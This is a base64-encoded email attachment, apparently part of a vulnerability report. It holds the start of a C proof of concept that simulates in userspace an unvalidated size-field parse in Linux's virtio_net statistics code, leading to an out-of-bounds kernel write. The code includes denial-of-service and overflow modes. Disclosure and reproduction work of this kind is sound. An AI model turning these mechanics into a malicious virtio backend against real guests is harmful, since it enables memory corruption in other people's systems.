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
kt0BHXdWUQMFBAA=
--000000000000b68c980663483555
Content-Type: application/octet-stream; name="poc-virtio-net-stats.c"
Content-Disposition: attachment; filename="poc-virtio-net-stats.c"
Content-Transfer-Encoding: base64
Content-ID: <f_mxztpbcl1>
X-Attachment-Id: f_mxztpbcl1

LyoKICogcG9jLXZpcnRpby1uZXQtc3RhdHMuYyAKICoKICogbGludXggYzkxMmMwYzk2M2RlOGNm
ZDU2MWRlMmY3NzExYTA2ZWIzYTYyM2Y2YyAKICogZHJpdmVycy9uZXQvdmlydGlvX25ldC5jOgog
KgogKiAgIF9fdmlydG5ldF9nZXRfaHdfc3RhdHMoKSAgIDo0OTk2ICBwYXJzZSBsb29wOyBoZHIt
PnNpemUgaXMgdGhlIHN0cmlkZSwgbm8gdmFsaWRhdGlvbgogKiAgIHZpcnRuZXRfZmlsbF9zdGF0
cygpICAgICAgIDo0ODY5ICBjdHgtPmRhdGFbb2Zmc2V0ICsgaV0gPSBsZTY0X3RvX2NwdSgqdikg
ICg6NDk4NCkKICogICB2cV90eXBlKCkgICAgICAgICAgICAgICAgICA6NjU3ICAgcWlkIHBhcml0
eSAtPiBSWC9UWCwgbm90IGJvdW5kZWQgYnkgY3Vycl9xdWV1ZV9wYWlycwogKiAgIHZpcnRuZXRf
c3RhdHNfY3R4X2luaXQoKSAgIDo0NTk5ICBvdXRwdXQgYnVmZmVyIHNpemVkIGZyb20gdGhlIHJl
cXVlc3RlZCBzdGF0cyBvbmx5CiAqCiAqIFRoZSByZXBseSBidWZmZXIgaXMgZmlsbGVkIGJ5IHRo
ZSB2aXJ0aW8gYmFja2VuZCAoUUVNVSwgdmhvc3QtdXNlciwgVkRVU0UpLgogKiBIZXJlIHRoZSBi
YWNrZW5kIGlzIHNpbXVsYXRlZDogYHJlcGx5YCBpcyBmdWxseSBhdHRhY2tlci1jb250cm9sbGVk
IGFuZAogKiBgcmVzX3NpemVgIGlzIHdoYXQgdGhlIGRyaXZlciBjb21wdXRlcyBmcm9tIGl0cyBv
d24gcmVxdWVzdAogKiAoa21hbGxvYyhyZXNfc2l6ZSksIDo1MDg2KS4gVGhlIHZpY3RpbSBpcyB0
aGUgZXRodG9vbCBzdGF0cyBhcnJheQogKiAoZ2V0X3NzZXRfY291bnQoKSwgOjUxMzApLgogKgog
KiBCdWlsdCB3aXRoIEFTYW4gdGhpcyByZXByb2R1Y2VzIHdoYXQgS0FTQU4gcmVwb3J0cyBpbiB0
aGUgZ3Vlc3QKICogKHNsYWItb3V0LW9mLWJvdW5kcyBXUklURSkuCiAqCiAqIE1vZGVzOiBiZW5p
Z24gfCBkb3MgfCBvb2IgfCBvb2ItbWF4IHwgZml4ZWQgICAoc2VlIHJ1bi5zaCkKICogQnVpbGQ6
IGdjYyAtZnNhbml0aXplPWFkZHJlc3MgLWcgLU8wIC1vIHBvYyBwb2MtdmlydGlvLW5ldC1zdGF0
cy5jCiAqLwojaW5jbHVkZSA8ZW5kaWFuLmg+CiNpbmNsdWRlIDxzaWduYWwuaD4KI2luY2x1ZGUg
PHN0ZGJvb2wuaD4KI2luY2x1ZGUgPHN0ZGludC5oPgojaW5jbHVkZSA8c3RkaW8uaD4KI2luY2x1
ZGUgPHN0ZGxpYi5oPgojaW5jbHVkZSA8c3RyaW5nLmg+CiNpbmNsdWRlIDx1bmlzdGQuaD4KCnR5
cGVkZWYgdWludDhfdCAgdTg7CnR5cGVkZWYgdWludDE2X3QgdTE2Owp0eXBlZGVmIHVpbnQzMl90
IHUzMjsKdHlwZWRlZiB1aW50NjRfdCB1NjQ7CnR5cGVkZWYgdWludDE2X3QgX19sZTE2Owp0eXBl
ZGVmIHVpbnQ2NF90IF9fbGU2NDsKCiNkZWZpbmUgQVJSQVlfU0laRShhKSAoc2l6ZW9mKGEpIC8g
c2l6ZW9mKChhKVswXSkpCgpzdGF0aWMgaW5saW5lIHUxNiBsZTE2X3RvX2NwdShfX2xlMTYgeCkg
eyByZXR1cm4gbGUxNnRvaCh4KTsgfQpzdGF0aWMgaW5saW5lIHU2NCBsZTY0X3RvX2NwdShfX2xl
NjQgeCkgeyByZXR1cm4gbGU2NHRvaCh4KTsgfQpzdGF0aWMgaW5saW5lIF9fbGUxNiBjcHVfdG9f
bGUxNih1MTYgeCkgeyByZXR1cm4gaHRvbGUxNih4KTsgfQoKc3RhdGljIHZvbGF0aWxlIHVuc2ln
bmVkIGxvbmcgbG9uZyBnX2l0ZXJzOwoKLyogLS0tLSBpbmNsdWRlL3VhcGkvbGludXgvdmlydGlv
X25ldC5oOiByZXBseSByZWNvcmQgaGVhZGVyICg4IGJ5dGVzKSAtLS0tICovCnN0cnVjdCB2aXJ0
aW9fbmV0X3N0YXRzX3JlcGx5X2hkciB7Cgl1OCAgICAgdHlwZTsKCXU4ICAgICByZXNlcnZlZDsK
CV9fbGUxNiBzaXplOyAgICAgICAgICAvKiByZWNvcmQgc2l6ZSBpbmNsLiBoZWFkZXIsIGRldmlj
ZS1zdXBwbGllZCAqLwoJX19sZTE2IHZxX2luZGV4OyAgICAgIC8qIGRldmljZS1zdXBwbGllZCAq
LwoJX19sZTE2IF9yZXMxOwp9OwoKLyogcmVwbHkgcmVjb3JkIHR5cGVzIChzeW1ib2xpYzsgdmFs
dWVzIGZvbGxvdyB0aGUgZHJpdmVyJ3MgUkVQTFlfKiBjb21wYXJpc29ucykgKi8KI2RlZmluZSBS
RVBMWV9SWF9CQVNJQyAxCiNkZWZpbmUgUkVQTFlfUlhfQ1NVTSAgMgojZGVmaW5lIFJFUExZX1JY
X1NQRUVEIDMKI2RlZmluZSBSRVBMWV9UWF9CQVNJQyA0CiNkZWZpbmUgUkVQTFlfVFhfR1NPICAg
NQojZGVmaW5lIFJFUExZX1RYX1NQRUVEIDYKI2RlZmluZSBSRVBMWV9DVlEgICAgICA3CgovKiBk
ZXZpY2Utc3RhdCBjbGFzc2VzIG5lZ290aWF0ZWQgdmlhIFZJUlRJT19ORVRfRl9ERVZJQ0VfU1RB
VFMgKi8KI2RlZmluZSBDQVBfUlhfQkFTSUMgKDFVTEwgPDwgMCkKI2RlZmluZSBDQVBfUlhfQ1NV
TSAgKDFVTEwgPDwgMSkKI2RlZmluZSBDQVBfUlhfU1BFRUQgKDFVTEwgPDwgMikKI2RlZmluZSBD
QVBfVFhfQkFTSUMgKDFVTEwgPDwgMykKI2RlZmluZSBDQVBfVFhfR1NPICAgKDFVTEwgPDwgNCkK
I2RlZmluZSBDQVBfVFhfU1BFRUQgKDFVTEwgPDwgNSkKI2RlZmluZSBDQVBfQ1ZRICAgICAgKDFV
TEwgPDwgNikKI2RlZmluZSBDQVBfQUxMIChDQVBfUlhfQkFTSUMgfCBDQVBfUlhfQ1NVTSB8IENB
UF9SWF9TUEVFRCB8IFwKCQkgQ0FQX1RYX0JBU0lDIHwgQ0FQX1RYX0dTTyB8IENBUF9UWF9TUEVF
RCB8IENBUF9DVlEpCgojZGVmaW5lIFZJUlRORVRfUV9UWVBFX1JYIDAKI2RlZmluZSBWSVJUTkVU
X1FfVFlQRV9UWCAxCiNkZWZpbmUgVklSVE5FVF9RX1RZUEVfQ1EgMgoKc3RydWN0IHZpcnRuZXRf
aW5mbyB7Cgl1bnNpZ25lZCBpbnQgY3Vycl9xdWV1ZV9wYWlyczsKCXVuc2lnbmVkIGludCBtYXhf
cXVldWVfcGFpcnM7Cgl1NjQgICAgICAgICAgZGV2aWNlX3N0YXRzX2NhcDsKfTsKCnN0cnVjdCB2
aXJ0bmV0X3N0YXRfZGVzYyB7Cgljb25zdCBjaGFyICpuYW1lOwoJc2l6ZV90ICAgICAgb2Zmc2V0
OyAgIC8qIGZpZWxkIG9mZnNldCBpbnNpZGUgdGhlIHJlcGx5IHJlY29yZCAqLwp9OwoKLyogLS0t
LSBkZXNjIHRhYmxlczogZXhhY3QgY291bnRzIGZyb20gdmlydGlvX25ldC5jOjE1My0yMjggLS0t
LSAqLwpzdGF0aWMgY29uc3Qgc3RydWN0IHZpcnRuZXRfc3RhdF9kZXNjIHZpcnRuZXRfc3Ffc3Rh
dHNfZGVzY1tdID0gewoJeyAieGRwX3R4IiwgOCB9LCB7ICJ4ZHBfdHhfZHJvcHMiLCAxNiB9LCB7
ICJraWNrcyIsIDI0IH0sIHsgInR4X3RpbWVvdXRzIiwgMzIgfSwKfTsKc3RhdGljIGNvbnN0IHN0
cnVjdCB2aXJ0bmV0X3N0YXRfZGVzYyB2aXJ0bmV0X3JxX3N0YXRzX2Rlc2NbXSA9IHsKCXsgImRy
b3BzIiwgOCB9LCB7ICJ4ZHBfcGFja2V0cyIsIDE2IH0sIHsgInhkcF90eCIsIDI0IH0sCgl7ICJ4
ZHBfcmVkaXJlY3RzIiwgMzIgfSwgeyAieGRwX2Ryb3BzIiwgNDAgfSwgeyAia2lja3MiLCA0OCB9
LAp9OwpzdGF0aWMgY29uc3Qgc3RydWN0IHZpcnRuZXRfc3RhdF9kZXNjIHZpcnRuZXRfc3RhdHNf
Y3ZxX2Rlc2NbXSA9IHsKCXsgImNvbW1hbmRfbnVtIiwgOCB9LCB7ICJva19udW0iLCAxNiB9LAp9
OwpzdGF0aWMgY29uc3Qgc3RydWN0IHZpcnRuZXRfc3RhdF9kZXNjIHZpcnRuZXRfc3RhdHNfcnhf
YmFzaWNfZGVzY1tdID0gewoJeyAicnhfcGFja2V0cyIsIDggfSwgeyAicnhfYnl0ZXMiLCAxNiB9
LCB7ICJyeF9ub3RpZmljYXRpb25zIiwgMjQgfSwgeyAicnhfaW50ZXJydXB0cyIsIDMyIH0sCn07
CnN0YXRpYyBjb25zdCBzdHJ1Y3QgdmlydG5ldF9zdGF0X2Rlc2MgdmlydG5ldF9zdGF0c190eF9i
YXNpY19kZXNjW10gPSB7Cgl7ICJ0eF9wYWNrZXRzIiwgOCB9LCB7ICJ0eF9ieXRlcyIsIDE2IH0s
IHsgInR4X25vdGlmaWNhdGlvbnMiLCAyNCB9LCB7ICJ0eF9pbnRlcnJ1cHRzIiwgMzIgfSwKfTsK
c3RhdGljIGNvbnN0IHN0cnVjdCB2aXJ0bmV0X3N0YXRfZGVzYyB2aXJ0bmV0X3N0YXRzX3J4X2Nz
dW1fZGVzY1tdID0gewoJeyAicnhfbmVlZHNfY3N1bSIsIDggfSwKfTsKc3RhdGljIGNvbnN0IHN0
cnVjdCB2aXJ0bmV0X3N0YXRfZGVzYyB2aXJ0bmV0X3N0YXRzX3R4X2dzb19kZXNjW10gPSB7Cgl7
ICJ0eF9nc29fcGFja2V0c19ub3NlZyIsIDggfSwgeyAidHhfZ3NvX2J5dGVzX25vc2VnIiwgMTYg
fSwKfTsKc3RhdGljIGNvbnN0IHN0cnVjdCB2aXJ0bmV0X3N0YXRfZGVzYyB2aXJ0bmV0X3N0YXRz
X3J4X3NwZWVkX2Rlc2NbXSA9IHsKCXsgInJ4X3JhdGVsaW1pdF9ieXRlcyIsIDggfSwKfTsKc3Rh
dGljIGNvbnN0IHN0cnVjdCB2aXJ0bmV0X3N0YXRfZGVzYyB2aXJ0bmV0X3N0YXRzX3R4X3NwZWVk
X2Rlc2NbXSA9IHsKCXsgInR4X3JhdGVsaW1pdF9ieXRlcyIsIDggfSwKfTsKCnN0cnVjdCB2aXJ0
bmV0X3N0YXRzX2N0eCB7Cglib29sIHRvX3FzdGF0OwoJdTMyICBkZXNjX251bVszXTsKCXU2NCAg
Yml0bWFwWzNdOwoJdTMyICBzaXplWzNdOwoJdTY0ICpkYXRhOwp9OwoKc3RhdGljIGludCB2cV90
eXBlKHN0cnVjdCB2aXJ0bmV0X2luZm8gKnZpLCBpbnQgcWlkKSAgICAgICAgICAvKiB2aXJ0aW9f
bmV0LmM6NjU3ICovCnsKCWlmIChxaWQgPT0gKGludCkodmktPm1heF9xdWV1ZV9wYWlycyAqIDIp
KQoJCXJldHVybiBWSVJUTkVUX1FfVFlQRV9DUTsKCWlmIChxaWQgJSAyKQoJCXJldHVybiBWSVJU
TkVUX1FfVFlQRV9UWDsKCXJldHVybiBWSVJUTkVUX1FfVFlQRV9SWDsKfQoKc3RhdGljIHZvaWQg
dmlydG5ldF9zdGF0c19jdHhfaW5pdChzdHJ1Y3QgdmlydG5ldF9pbmZvICp2aSwgICAvKiA6NDU5
OSwgZXRodG9vbCBwYXRoICovCgkJCQkgICBzdHJ1Y3QgdmlydG5ldF9zdGF0c19jdHggKmN0eCwg
dTY0ICpkYXRhKQp7Cgl1MzIgcXVldWVfdHlwZTsKCgltZW1zZXQoY3R4LCAwLCBzaXplb2YoKmN0
eCkpOwoJY3R4LT5kYXRhICAgID0gZGF0YTsKCWN0eC0+dG9fcXN0YXQgPSBmYWxzZTsKCgljdHgt
PmRlc2NfbnVtW1ZJUlRORVRfUV9UWVBFX1JYXSA9IEFSUkFZX1NJWkUodmlydG5ldF9ycV9zdGF0
c19kZXNjKTsKCWN0eC0+ZGVzY19udW1bVklSVE5FVF9RX1RZUEVfVFhdID0gQVJSQVlfU0laRSh2
aXJ0bmV0X3NxX3N0YXRzX2Rlc2MpOwoKCWlmICh2aS0+ZGV2aWNlX3N0YXRzX2NhcCAmIENBUF9D
VlEpIHsKCQlxdWV1ZV90eXBlID0gVklSVE5FVF9RX1RZUEVfQ1E7CgkJY3R4LT5iaXRtYXBbcXVl
dWVfdHlwZV0gfD0gQ0FQX0NWUTsKCQljdHgtPmRlc2NfbnVtW3F1ZXVlX3R5cGVdICs9IEFSUkFZ
X1NJWkUodmlydG5ldF9zdGF0c19jdnFfZGVzYyk7CgkJY3R4LT5zaXplW3F1ZXVlX3R5cGVdICAg
ICArPSBzaXplb2Yoc3RydWN0IHZpcnRpb19uZXRfc3RhdHNfcmVwbHlfaGRyKSArIDE2OwoJfQoK
CXF1ZXVlX3R5cGUgPSBWSVJUTkVUX1FfVFlQRV9SWDsKCWlmICh2aS0+ZGV2aWNlX3N0YXRzX2Nh
cCAmIENBUF9SWF9CQVNJQykgewoJCWN0eC0+Yml0bWFwW3F1ZXVlX3R5cGVdIHw9IENBUF9SWF9C
QVNJQzsKCQljdHgtPmRlc2NfbnVtW3F1ZXVlX3R5cGVdICs9IEFSUkFZX1NJWkUodmlydG5ldF9z
dGF0c19yeF9iYXNpY19kZXNjKTsKCQljdHgtPnNpemVbcXVldWVfdHlwZV0gICAgICs9IHNpemVv
ZihzdHJ1Y3QgdmlydGlvX25ldF9zdGF0c19yZXBseV9oZHIpICsgMzI7Cgl9CglpZiAodmktPmRl
dmljZV9zdGF0c19jYXAgJiBDQVBfUlhfQ1NVTSkgewoJCWN0eC0+Yml0bWFwW3F1ZXVlX3R5cGVd
IHw9IENBUF9SWF9DU1VNOwoJCWN0eC0+ZGVzY19udW1bcXVldWVfdHlwZV0gKz0gQVJSQVlfU0la
RSh2aXJ0bmV0X3N0YXRzX3J4X2NzdW1fZGVzYyk7CgkJY3R4LT5zaXplW3F1ZXVlX3R5cGVdICAg
ICArPSBzaXplb2Yoc3RydWN0IHZpcnRpb19uZXRfc3RhdHNfcmVwbHlfaGRyKSArIDg7Cgl9Cglp
ZiAodmktPmRldmljZV9zdGF0c19jYXAgJiBDQVBfUlhfU1BFRUQpIHsKCQljdHgtPmJpdG1hcFtx
dWV1ZV90eXBlXSB8PSBDQVBfUlhfU1BFRUQ7CgkJY3R4LT5kZXNjX251bVtxdWV1ZV90eXBlXSAr
PSBBUlJBWV9TSVpFKHZpcnRuZXRfc3RhdHNfcnhfc3BlZWRfZGVzYyk7CgkJY3R4LT5zaXplW3F1
ZXVlX3R5cGVdICAgICArPSBzaXplb2Yoc3RydWN0IHZpcnRpb19uZXRfc3RhdHNfcmVwbHlfaGRy
KSArIDg7Cgl9CgoJcXVldWVfdHlwZSA9IFZJUlRORVRfUV9UWVBFX1RYOwoJaWYgKHZpLT5kZXZp
Y2Vfc3RhdHNfY2FwICYgQ0FQX1RYX0JBU0lDKSB7CgkJY3R4LT5iaXRtYXBbcXVldWVfdHlwZV0g
fD0gQ0FQX1RYX0JBU0lDOwoJCWN0eC0+ZGVzY19udW1bcXVldWVfdHlwZV0gKz0gQVJSQVlfU0la
RSh2aXJ0bmV0X3N0YXRzX3R4X2Jhc2ljX2Rlc2MpOwoJCWN0eC0+c2l6ZVtxdWV1ZV90eXBlXSAg
ICAgKz0gc2l6ZW9mKHN0cnVjdCB2aXJ0aW9fbmV0X3N0YXRzX3JlcGx5X2hkcikgKyAzMjsKCX0K
CWlmICh2aS0+ZGV2aWNlX3N0YXRzX2NhcCAmIENBUF9UWF9HU08pIHsKCQljdHgtPmJpdG1hcFtx
dWV1ZV90eXBlXSB8PSBDQVBfVFhfR1NPOwoJCWN0eC0+ZGVzY19udW1bcXVldWVfdHlwZV0gKz0g
QVJSQVlfU0laRSh2aXJ0bmV0X3N0YXRzX3R4X2dzb19kZXNjKTsKCQljdHgtPnNpemVbcXVldWVf
dHlwZV0gICAgICs9IHNpemVvZihzdHJ1Y3QgdmlydGlvX25ldF9zdGF0c19yZXBseV9oZHIpICsg
MTY7Cgl9CglpZiAodmktPmRldmljZV9zdGF0c19jYXAgJiBDQVBfVFhfU1BFRUQpIHsKCQljdHgt
PmJpdG1hcFtxdWV1ZV90eXBlXSB8PSBDQVBfVFhfU1BFRUQ7CgkJY3R4LT5kZXNjX251bVtxdWV1
ZV90eXBlXSArPSBBUlJBWV9TSVpFKHZpcnRuZXRfc3RhdHNfdHhfc3BlZWRfZGVzYyk7CgkJY3R4
LT5zaXplW3F1ZXVlX3R5cGVdICAgICArPSBzaXplb2Yoc3RydWN0IHZpcnRpb19uZXRfc3RhdHNf
cmVwbHlfaGRyKSArIDg7Cgl9Cn0KCnN0YXRpYyB2b2lkIHZpcnRuZXRfZmlsbF9zdGF0cyhzdHJ1
Y3QgdmlydG5ldF9pbmZvICp2aSwgdTMyIHFpZCwgICAvKiA6NDg2OSAqLwoJCQkgICAgICAgc3Ry
dWN0IHZpcnRuZXRfc3RhdHNfY3R4ICpjdHgsCgkJCSAgICAgICBjb25zdCB1OCAqYmFzZSwgYm9v
bCBkcnZfc3RhdHMsIHU4IHJlcGx5X3R5cGUpCnsKCXUzMiBxdWV1ZV90eXBlLCBudW1fcngsIG51
bV90eCwgbnVtX2NxOwoJY29uc3Qgc3RydWN0IHZpcnRuZXRfc3RhdF9kZXNjICpkZXNjOwoJdTY0
IG9mZnNldCwgYml0bWFwOwoJY29uc3QgX19sZTY0ICp2OwoJaW50IGksIG51bTsKCgkodm9pZClk
cnZfc3RhdHM7ICAgLyogdGhpcyBQb0MgbWlycm9ycyB0aGUgZGV2aWNlLXJlcGx5IHBhdGggb25s
eSAqLwoKCW51bV9jcSA9IGN0eC0+ZGVzY19udW1bVklSVE5FVF9RX1RZUEVfQ1FdOwoJbnVtX3J4
ID0gY3R4LT5kZXNjX251bVtWSVJUTkVUX1FfVFlQRV9SWF07CgludW1fdHggPSBjdHgtPmRlc2Nf
bnVtW1ZJUlRORVRfUV9UWVBFX1RYXTsKCglxdWV1ZV90eXBlID0gdnFfdHlwZSh2aSwgcWlkKTsK
CWJpdG1hcCAgICAgPSBjdHgtPmJpdG1hcFtxdWV1ZV90eXBlXTsKCgkvKiBza2lwIHRoZSB0b3Rh
bCBmaWVsZHMgb2YgcGFpcnMgKi8KCW9mZnNldCA9IG51bV9yeCArIG51bV90eDsKCglpZiAocXVl
dWVfdHlwZSA9PSBWSVJUTkVUX1FfVFlQRV9UWCkgewoJCW9mZnNldCArPSBudW1fY3EgKyBudW1f
cnggKiB2aS0+Y3Vycl9xdWV1ZV9wYWlycyArIG51bV90eCAqIChxaWQgLyAyKTsgICAvKiA6NDg5
NCAqLwoJCW51bSA9IEFSUkFZX1NJWkUodmlydG5ldF9zcV9zdGF0c19kZXNjKTsKCQlvZmZzZXQg
Kz0gbnVtOwoJfSBlbHNlIGlmIChxdWV1ZV90eXBlID09IFZJUlRORVRfUV9UWVBFX1JYKSB7CgkJ
b2Zmc2V0ICs9IG51bV9jcSArIG51bV9yeCAqIChxaWQgLyAyKTsgICAgICAgICAgICAgICAgICAg
ICAgICAgICAgICAgICAgIC8qIDo0OTA1ICovCgkJbnVtID0gQVJSQVlfU0laRSh2aXJ0bmV0X3Jx
X3N0YXRzX2Rlc2MpOwoJCW9mZnNldCArPSBudW07Cgl9CgoJaWYgKGJpdG1hcCAmIENBUF9DVlEp
IHsKCQlkZXNjID0gJnZpcnRuZXRfc3RhdHNfY3ZxX2Rlc2NbMF07CgkJbnVtID0gQVJSQVlfU0la
RSh2aXJ0bmV0X3N0YXRzX2N2cV9kZXNjKTsKCQlpZiAocmVwbHlfdHlwZSA9PSBSRVBMWV9DVlEp
CgkJCWdvdG8gZm91bmQ7CgkJb2Zmc2V0ICs9IG51bTsKCX0KCWlmIChiaXRtYXAgJiBDQVBfUlhf
QkFTSUMpIHsKCQlkZXNjID0gJnZpcnRuZXRfc3RhdHNfcnhfYmFzaWNfZGVzY1swXTsKCQludW0g
PSBBUlJBWV9TSVpFKHZpcnRuZXRfc3RhdHNfcnhfYmFzaWNfZGVzYyk7CgkJaWYgKHJlcGx5X3R5
cGUgPT0gUkVQTFlfUlhfQkFTSUMpCgkJCWdvdG8gZm91bmQ7CgkJb2Zmc2V0ICs9IG51bTsKCX0K
CWlmIChiaXRtYXAgJiBDQVBfUlhfQ1NVTSkgewoJCWRlc2MgPSAmdmlydG5ldF9zdGF0c19yeF9j
c3VtX2Rlc2NbMF07CgkJbnVtID0gQVJSQVlfU0laRSh2aXJ0bmV0X3N0YXRzX3J4X2NzdW1fZGVz
Yyk7CgkJaWYgKHJlcGx5X3R5cGUgPT0gUkVQTFlfUlhfQ1NVTSkKCQkJZ290byBmb3VuZDsKCQlv
ZmZzZXQgKz0gbnVtOwoJfQoJaWYgKGJpdG1hcCAmIENBUF9SWF9TUEVFRCkgewoJCWRlc2MgPSAm
dmlydG5ldF9zdGF0c19yeF9zcGVlZF9kZXNjWzBdOwoJCW51bSA9IEFSUkFZX1NJWkUodmlydG5l
dF9zdGF0c19yeF9zcGVlZF9kZXNjKTsKCQlpZiAocmVwbHlfdHlwZSA9PSBSRVBMWV9SWF9TUEVF
RCkKCQkJZ290byBmb3VuZDsKCQlvZmZzZXQgKz0gbnVtOwoJfQoJaWYgKGJpdG1hcCAmIENBUF9U
WF9CQVNJQykgewoJCWRlc2MgPSAmdmlydG5ldF9zdGF0c190eF9iYXNpY19kZXNjWzBdOwoJCW51
bSA9IEFSUkFZX1NJWkUodmlydG5ldF9zdGF0c190eF9iYXNpY19kZXNjKTsKCQlpZiAocmVwbHlf
dHlwZSA9PSBSRVBMWV9UWF9CQVNJQykKCQkJZ290byBmb3VuZDsKCQlvZmZzZXQgKz0gbnVtOwoJ
fQoJaWYgKGJpdG1hcCAmIENBUF9UWF9HU08pIHsKCQlkZXNjID0gJnZpcnRuZXRfc3RhdHNfdHhf
